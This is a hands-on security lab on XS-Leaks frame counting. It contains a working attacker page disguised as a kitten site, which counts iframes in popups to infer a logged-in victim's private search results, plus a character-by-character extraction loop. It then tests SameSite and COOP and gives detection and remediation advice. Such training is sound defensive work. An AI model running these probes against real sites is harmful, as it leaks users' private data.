# Lab: XS-Leaks Frame Counting

Read a logged-in victim's private search results from a completely unrelated origin by counting the frames in a cross-origin window — a value the Same-Origin Policy has always allowed you to read — then measure which of `SameSite` and `Cross-Origin-Opener-Policy` actually closes it.

> [!warning] Authorized use only
> Run this only against the disposable targets written below, on an isolated host, bound to
> `127.0.0.1`, in a throwaway browser profile with no sessions to anything you care about. An
> XS-Leak run against a real site reads another person's private data from their browser; that is
> unauthorised access regardless of how indirect the channel is.

**Module:** Client-Side Attacks · **Target:** self-hosted Flask app plus a static attacker origin (both written below) · **Difficulty:** Advanced · **Time:** ~60 min · **OWASP:** A01:2021

---

## Objective

Extract information across an origin boundary without ever reading a cross-origin response, and leave able to state exactly which control stops it. By the end you will have:

1. Built a target whose search page renders **one `<iframe>` per result**, so its hit count is structurally observable.
2. Written an attacker page that opens the target with `window.open` and reads `win.frames.length`.
3. Recovered a **yes/no answer per search term** about documents you have no authorisation to see, and captured the numbers.
4. Confirmed that `SameSite=Lax` — the modern browser default — **does not** stop this attack, and understood the specific reason.
5. Confirmed that `SameSite=Strict` **does**.
6. Confirmed that `Cross-Origin-Opener-Policy: same-origin` **does**, by severing the window reference itself.
7. Understood why `X-Frame-Options` is irrelevant here.

Every browser result below was captured from a real run in **Chrome 151** (`Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36`) driven by Playwright. Browser behaviour in this area is versioned and engine-specific — re-run the measurements on the engines your target's users actually have, and say which you tested.

## Prerequisites

Knowledge:

- What the Same-Origin Policy does and, more importantly, what it deliberately does **not** hide. Read [[Same-Origin-Policy]] and then [[XS-Leaks]], which this lab is the hands-on companion to.
- The distinction between a *cross-site* and a *cross-origin* request, because `SameSite` is about the former.
- `SameSite` cookie semantics, including the top-level-navigation carve-out — [[SameSite-Cookie-Bypass]] and [[Cookie-Attributes]].

Tooling:

- `python3` with Flask (**3.1.3** here) for the target, and `python3 -m http.server` for the attacker origin.
- A Chromium-based browser. A throwaway profile:

  ```bash
  chromium --user-data-dir=/tmp/xsleak-profile --no-first-run --disable-extensions
  ```

- `curl` for the server-side baseline.

> [!note] Two origins, one host
> `http://127.0.0.1:5005` and `http://localhost:5006` are different origins **and** different sites
> — cookies are host-scoped and neither has a registrable domain — which is exactly the boundary the
> attack has to cross. Cookies ignore port numbers, so a cookie set for `127.0.0.1` is sent to every
> port on `127.0.0.1`; that fact is used deliberately in the WebSocket sibling lab and is worth
> keeping in mind here too.

## Environment Setup

### 1. Check the ports

```bash
ss -ltn | grep -E ':(5005|5006)\b' || echo 'both free'
```

### 2. Write the target

```bash
mkdir -p ~/labs/xsleak/evil && cd ~/labs/xsleak
```

Save as `target.py`:

```python
#!/usr/bin/env python3
"""Target: a logged-in search page. One <iframe> per hit -> the hit count is
observable cross-origin through window.frames.length."""
from flask import Flask, request, make_response

app = Flask(__name__)
DOCS = {                       # carlos's private documents
    "carlos": ["salary-review-2026.pdf", "salary-band-notes.md",
               "acquisition-plan.docx", "hr-complaint-4417.pdf"]
}

PAGE = """<!doctype html><html lang="en"><head><meta charset="utf-8">
<title>Docs search</title></head><body>
<h1>Results for {q}</h1>
{frames}
</body></html>"""

@app.get("/login")
def login():
    r = make_response("logged in as carlos\n")
    r.set_cookie("session", "sess-carlos-9f83", samesite="None", secure=True)
    return r

@app.get("/login-lax")
def login_lax():
    r = make_response("logged in as carlos (SameSite=Lax)\n")
    r.set_cookie("session", "sess-carlos-9f83", samesite="Lax")
    return r

@app.get("/login-strict")
def login_strict():
    r = make_response("logged in as carlos (SameSite=Strict)\n")
    r.set_cookie("session", "sess-carlos-9f83", samesite="Strict")
    return r

@app.get("/search")
def search():
    q = request.args.get("q", "")
    if request.cookies.get("session") != "sess-carlos-9f83":
        return make_response("<html><body><h1>Please log in</h1></body></html>", 401)
    hits = [d for d in DOCS["carlos"] if q.lower() in d.lower()] if q else []
    frames = "\n".join('<iframe src="/preview?doc=%s" width="200" height="60"></iframe>' % h
                       for h in hits)
    resp = make_response(PAGE.format(q=q, frames=frames))
    if request.args.get("coop"):
        resp.headers["Cross-Origin-Opener-Policy"] = "same-origin"
    return resp

@app.get("/preview")
def preview():
    return "<html><body>preview of %s</body></html>" % request.args.get("doc", "")

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5005)
```

The three `login*` routes exist so you can flip one variable at a time in the remediation experiments. `?coop=1` does the same for the header.

### 3. Write the attacker page

Save as `evil/index.html`:

```html
<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Free Kitten Pictures</title></head>
<body>
<h1>Free Kitten Pictures</h1>
<button id="go">Show me kittens</button>
<pre id="out"></pre>
<script>
const TARGET = 'http://127.0.0.1:5005/search?q=';
const WORDS  = ['salary', 'acquisition', 'hr-complaint', 'pension', 'redundancy', 'zzz'];
const out = document.getElementById('out');

function probe(term) {
  return new Promise(resolve => {
    // window.open, not an iframe: frames.length is readable cross-origin even
    // when X-Frame-Options would forbid framing.
    const win = window.open(TARGET + encodeURIComponent(term), '_blank',
                            'width=200,height=200,left=3000,top=3000');
    setTimeout(() => {
      let n = null;
      try { n = win.frames.length; } catch (e) { n = 'blocked:' + e.name; }
      win.close();
      resolve(n);
    }, 1200);
  });
}

document.getElementById('go').onclick = async () => {
  for (const w of WORDS) {
    const n = await probe(w);
    out.textContent += w.padEnd(16) + ' frames=' + n + '\n';
  }
};
</script>
</body></html>
```

### 4. Start both and verify the server-side baseline

```bash
python3 target.py &
( cd evil && python3 -m http.server 5006 --bind 127.0.0.1 & )
```

```bash
curl -s -i 'http://127.0.0.1:5005/search?q=salary' | head -1
curl -s --cookie 'session=sess-carlos-9f83' 'http://127.0.0.1:5005/search?q=salary'
```

```text
HTTP/1.1 401 UNAUTHORIZED
```

```html
<!doctype html><html lang="en"><head><meta charset="utf-8">
<title>Docs search</title></head><body>
<h1>Results for salary</h1>
<iframe src="/preview?doc=salary-review-2026.pdf" width="200" height="60"></iframe>
<iframe src="/preview?doc=salary-band-notes.md" width="200" height="60"></iframe>
</body></html>
```

Two hits produce two iframes, no hits produce none. The application is doing nothing unusual — this is how a result grid with per-item previews is normally built.

---

## Walkthrough

### Step 1 — Understand what the attacker is allowed to read

The Same-Origin Policy blocks reading a cross-origin *document*: `win.document`, `win.document.body`, the response body, the DOM. It has never blocked a small set of **structural** properties that exist for legitimate framing use cases. The most useful of those is `window.frames.length` — the number of child browsing contexts.

That is the whole leak. The attacker cannot read a single character of the victim's search results, but they can count the iframes, and the application has helpfully made the count equal to the number of matching private documents.

Note carefully what is *not* required: no XSS, no CSRF token, no injection, no misconfiguration in the ordinary sense. The application renders correct HTML with correct authentication. The channel is the DOM's own structure.

### Step 2 — Log the victim in

In the throwaway browser profile, visit:

```text
http://127.0.0.1:5005/login
```

That sets `session=sess-carlos-9f83` with `SameSite=None; Secure`. Chrome accepts a `Secure` cookie over plain HTTP on `127.0.0.1` because loopback is treated as a potentially trustworthy origin; on a real target this would be an HTTPS site.

We start with `SameSite=None` deliberately, to isolate one variable at a time. Steps 5 and 6 change it.

### Step 3 — Fire the leak

Navigate to `http://localhost:5006/index.html` and click the button. The click matters: `window.open` needs a user gesture or the popup blocker intervenes, which is a real constraint on this technique and one reason attackers dress the page up as something worth clicking.

Captured output:

```text
salary           frames=2
acquisition      frames=1
hr-complaint     frames=1
pension          frames=0
redundancy       frames=0
zzz              frames=0
```

Compare that against the private document list the attacker has never seen:

```text
salary-review-2026.pdf
salary-band-notes.md
acquisition-plan.docx
hr-complaint-4417.pdf
```

Every number is correct. From an unrelated origin, with no ability to read one byte of the response, the attacker has learned that the victim holds two salary documents, one acquisition document, one HR complaint, and nothing about pensions or redundancies. In a real engagement that is enough to answer questions like *"is this user under investigation?"*, *"does this account have access to case number 4417?"* or *"is this email address registered?"* — and each of those is a finding.

### Step 4 — Turn a counter into a search

One number per request looks weak. It is not, because the attacker chooses the query. A dictionary of terms turns a counter into a substring oracle, and a per-character loop turns it into extraction:

```javascript
// Recover a document name character by character, given the count oracle.
async function extend(prefix, alphabet) {
  for (const c of alphabet) {
    if (await probe(prefix + c) > 0) return prefix + c;
  }
  return null;                       // no extension: the name ends here
}
```

Cost is roughly `alphabet_size × length` probes — slow, noisy, but entirely mechanical. The general principle is worth stating in any report you write about this class: **a boolean oracle plus attacker-chosen input is equivalent to read access, given time.** That framing is what stops the finding being downgraded to "informational".

### Step 5 — Test `SameSite=Lax`, and be surprised

`SameSite=Lax` is the modern default for cookies without an explicit attribute, and it is widely — and wrongly — assumed to stop this. Set it and re-run:

```text
http://127.0.0.1:5005/login-lax     (sets session=…; Path=/; SameSite=Lax)
```

Then reload `http://localhost:5006/index.html` and click again. Captured:

```text
salary           frames=2
acquisition      frames=1
hr-complaint     frames=1
pension          frames=0
redundancy       frames=0
zzz              frames=0
```

**Identical.** Nothing changed.

The reason is precise and worth memorising: `SameSite=Lax` permits cookies on **top-level navigations using a safe method**, and `window.open` is exactly that — a top-level GET navigation into a new browsing context. Lax is designed to stop cross-site *subresource* requests and cross-site *POSTs*; the popup is neither. The very carve-out that keeps ordinary inbound links working keeps this attack working too.

This is why the `frames.length` variant of XS-Leaks is more durable than the ones that rely on `<iframe>`, `<img>` or `fetch` — those are subresource loads and Lax does neutralise them.

### Step 6 — Test `SameSite=Strict`

```text
http://127.0.0.1:5005/login-strict  (sets session=…; Path=/; SameSite=Strict)
```

Re-run the attacker page. Captured:

```text
salary           frames=0
acquisition      frames=0
hr-complaint     frames=0
pension          frames=0
redundancy       frames=0
zzz              frames=0
```

Every probe returns zero. The cookie was withheld even on the top-level navigation, so the popup received the unauthenticated `401` page, which contains no iframes. The oracle now answers the same for every input, which is the definition of a dead channel.

`Strict` works — and it also breaks every inbound link from an email, a search engine or a partner site, which is why applications hesitate to use it on their primary session cookie. The standard compromise is a two-cookie scheme: a `Strict` cookie that authorises sensitive reads and a `Lax` one that merely proves you have a session. See [[SameSite-Cookie-Bypass]] for how that pattern is attacked in turn.

### Step 7 — Test `Cross-Origin-Opener-Policy`

The other control operates on the *window reference* rather than on the cookie. Add `?coop=1` to make the target send `Cross-Origin-Opener-Policy: same-origin`:

```bash
curl -s -i --cookie 'session=sess-carlos-9f83' \
  'http://127.0.0.1:5005/search?q=salary&coop=1' | grep -i 'cross-origin'
```

```text
Cross-Origin-Opener-Policy: same-origin
```

A comparison page that probes each term both ways produced:

```text
no-coop  salary         frames=2
no-coop  acquisition    frames=1
no-coop  pension        frames=0
coop     salary         frames=blocked:TypeError
coop     acquisition    frames=blocked:TypeError
coop     pension        frames=blocked:TypeError
```

With COOP set, the opener and the opened document are placed in separate browsing-context groups, the reference the attacker holds is severed, and reading `win.frames` throws a `TypeError`. There is no number to leak because there is no window to ask.

This is the fix that does not depend on cookie policy, does not break inbound links, and generalises to the *whole* family of `window`-reference XS-Leaks — `frames.length`, `win.length`, `win.closed` timing, `history.length` and the navigation-count variants. Cover it properly in [[Cross-Origin-Isolation-Headers]].

### Step 8 — Note what is *not* a defence

`X-Frame-Options: DENY` and CSP `frame-ancestors 'none'` do nothing here, and understanding why matters. Those headers stop the target being placed *inside* an attacker's frame. This attack does the opposite: it opens the target in its own top-level window and counts the frames *inside the target*. The framing controls are not in the request path at all.

Reporting "XS-Leak present" on an application that has `X-Frame-Options: DENY` and being told "we already block framing" is a conversation you will have; the sentence that ends it is the one above.

---

## Expected Result

> [!success] Proof of exploitation
> An attacker page served from `http://localhost:5006` recovered, for six chosen search terms, the
> exact number of matching private documents in carlos's account on `http://127.0.0.1:5005` —
> `salary=2, acquisition=1, hr-complaint=1, pension=0, redundancy=0, zzz=0` — matching the real
> document list, without reading any part of the response. In **Chrome 151** the same result was
> obtained with the session cookie set to `SameSite=None` and to `SameSite=Lax`; it collapsed to all
> zeros with `SameSite=Strict`, and reading `win.frames` threw `TypeError` once the target sent
> `Cross-Origin-Opener-Policy: same-origin`.

## Detection

This is the hardest detection story in the course, and pretending otherwise would be a disservice.

| Source | Signal |
| --- | --- |
| Application access log | Requests to `/search` with the victim's valid session, from the victim's own IP and User-Agent, at a rate and with a term distribution that does not match human use. |
| Application access log | `Sec-Fetch-Site: cross-site` together with `Sec-Fetch-Dest: document` and `Sec-Fetch-Mode: navigate` on a route that is normally reached from within the application. **This is the one genuinely reliable signal**, and it exists only if you log those headers — see [[Fetch-Metadata-Headers]]. |
| Application access log | An absent or foreign `Referer`, subject to the site's `Referrer-Policy`, which frequently strips it. |
| Behavioural analytics | A search history for one user consisting of dictionary-shaped terms with no clicks on any result. |

What a defender will **not** see: the leak itself. The attacker's read is a property access inside their own page. It generates no request, no log line and no telemetry anywhere. Everything in the table above detects the victim's *browser being driven*, not the extraction.

The practical consequence is that XS-Leaks are a design problem rather than a monitoring problem. The realistic controls are:

- **Reject cross-site navigations to sensitive routes** using Fetch Metadata: if `Sec-Fetch-Site: cross-site` and `Sec-Fetch-Dest: document` on `/search`, respond `403`. This is a resource-isolation policy, and it is the closest thing to a detection *and* a prevention at once.
- **Alert on search volume per session** relative to that user's baseline.
- **Test for the class proactively**, because you will never be told about it by a log.

## Remediation

Ranked by how much they actually remove.

**1. Send `Cross-Origin-Opener-Policy: same-origin` on every authenticated document.** This severs the window reference and kills the entire `window`-handle family of leaks at once.

```python
    resp.headers["Cross-Origin-Opener-Policy"] = "same-origin"
```

Verified above: the probe changed from `frames=2` to `blocked:TypeError`. Where a page legitimately needs to be opened by a third party (an OAuth popup, a payment window), `same-origin-allow-popups` on the *opener* is the usual accommodation — but the sensitive document itself should be `same-origin`. Full treatment in [[Cross-Origin-Isolation-Headers]].

**2. Apply a Fetch Metadata resource isolation policy.** Reject cross-site document navigations to routes that only make sense from inside the application:

```python
@app.before_request
def isolate():
    site = request.headers.get("Sec-Fetch-Site")
    dest = request.headers.get("Sec-Fetch-Dest")
    if site == "cross-site" and dest == "document" and request.path.startswith("/search"):
        return ("Forbidden", 403)
```

Fetch Metadata headers are browser-set and cannot be forged by page script, which is what makes this a real control rather than a heuristic. Older browsers omit them, so fail *open* only if you have decided that legacy support outweighs the leak — and record that decision. See [[Fetch-Metadata-Headers]].

**3. Use `SameSite=Strict` for the cookie that authorises sensitive reads.** Verified above to collapse the oracle completely. Pair it with a second, `Lax` cookie for non-sensitive session continuity if inbound links must keep working.

**4. Remove the structural correlation.** The deepest fix is that the DOM should not encode the answer. Render a fixed number of frames and populate them client-side, or render previews without child browsing contexts at all (`<img>`, inline HTML, a canvas). If the frame count is constant, there is nothing to count.

**5. Do not change response *size*, *status* or *timing* with the secret either.** Closing `frames.length` while leaving a 200-versus-404 difference on `/preview?doc=…` merely moves the oracle. XS-Leaks is a family; enumerate the observables in [[XS-Leaks]] and close them as a set.

Defence in depth, in priority order:

1. COOP on authenticated documents — removes the window-handle channel.
2. Fetch Metadata isolation — removes cross-site navigation to sensitive routes.
3. `SameSite=Strict` on the sensitive-read cookie.
4. Constant-shape responses — removes the correlation itself.
5. Rate limiting and behavioural alerting — raises cost, detects driving, fixes nothing.

The tempting-but-wrong fix is `X-Frame-Options: DENY`. It is a good header for other reasons and has no effect whatsoever on this attack.

## Cleanup

```bash
pkill -f 'python3 target.py'
pkill -f 'http.server 5006'
rm -rf ~/labs/xsleak
rm -rf /tmp/xsleak-profile        # the throwaway browser profile and its cookies
```

Close every popup the probe left open. The profile deletion matters: it holds the session cookie you set, and leaving a profile around with a live session is the same mistake the lab is about.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `win` is `null` and every probe returns `null-handle` | The popup blocker fired because there was no user gesture. | Trigger the probe from a real click; do not call it from the console or on page load. |
| Every probe returns `frames=0` including known-good terms | The victim session is not set, or `SameSite=Strict` is still in effect from step 6. | Re-visit `/login` (the `SameSite=None` route) and confirm `document.cookie` on the target origin. |
| `frames=blocked:SecurityError` on every probe | You read `win.document` somewhere instead of `win.frames.length`. | Only touch the allowed structural properties. |
| Chrome refuses the `Secure` cookie | You changed the host away from `127.0.0.1`/`localhost`. | Loopback is a trustworthy origin; any other host needs real HTTPS. |
| Results are inconsistent between runs | The 1200 ms wait is too short for the popup to finish loading. | Increase the timeout, or poll `win.frames.length` until it stops changing. |
| Firefox gives different answers | Engines differ in COOP, popup and `SameSite` defaults, and the defaults have changed over time. | Record the engine and version with every measurement; never generalise from one browser. |

## References

- The XS-Leaks Wiki — frame counting and the full attack catalogue: <https://xsleaks.dev/>
- MDN — `Window.frames`: <https://developer.mozilla.org/en-US/docs/Web/API/Window/frames>
- MDN — `Cross-Origin-Opener-Policy`: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cross-Origin-Opener-Policy>
- MDN — `Set-Cookie` `SameSite` attribute: <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie/SameSite>
- MDN — Fetch metadata request headers (`Sec-Fetch-Site`, `Sec-Fetch-Dest`, `Sec-Fetch-Mode`): <https://developer.mozilla.org/en-US/docs/Glossary/Fetch_metadata_request_header>
- HTML Standard (WHATWG) — cross-origin objects and the properties that remain accessible: <https://html.spec.whatwg.org/multipage/nav-history-apis.html>
- W3C Fetch Metadata Request Headers specification: <https://www.w3.org/TR/fetch-metadata/>
- web.dev — Resource isolation policy with Fetch Metadata: <https://web.dev/articles/fetch-metadata>
- CWE-203: Observable Discrepancy: <https://cwe.mitre.org/data/definitions/203.html>

## Related

- [[XS-Leaks]] — the technique note this lab drills, with the full observable catalogue beyond frame counting.
- [[Same-Origin-Policy]] — what the boundary actually promises, and the structural properties it never covered.
- [[Cross-Origin-Isolation-Headers]] — COOP, COEP and CORP, the control that closed this leak.
- [[Fetch-Metadata-Headers]] — the browser-set headers behind both the detection and the isolation policy.
- [[SameSite-Cookie-Bypass]] — why Lax did not help here, and how two-cookie schemes are attacked.
- [[Cookie-Attributes]] — the attribute reference behind steps 5 and 6.
- [[Clickjacking]] — the attack `X-Frame-Options` *does* stop, and why it is a different problem.
- [[Lab-WebSocket-Hijacking]] — the sibling lab where the same cookie policy decides the outcome on a different protocol.
- [[Client-Side-Security-Review]] — the capstone that assesses this alongside the rest of the browser-trust surface.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
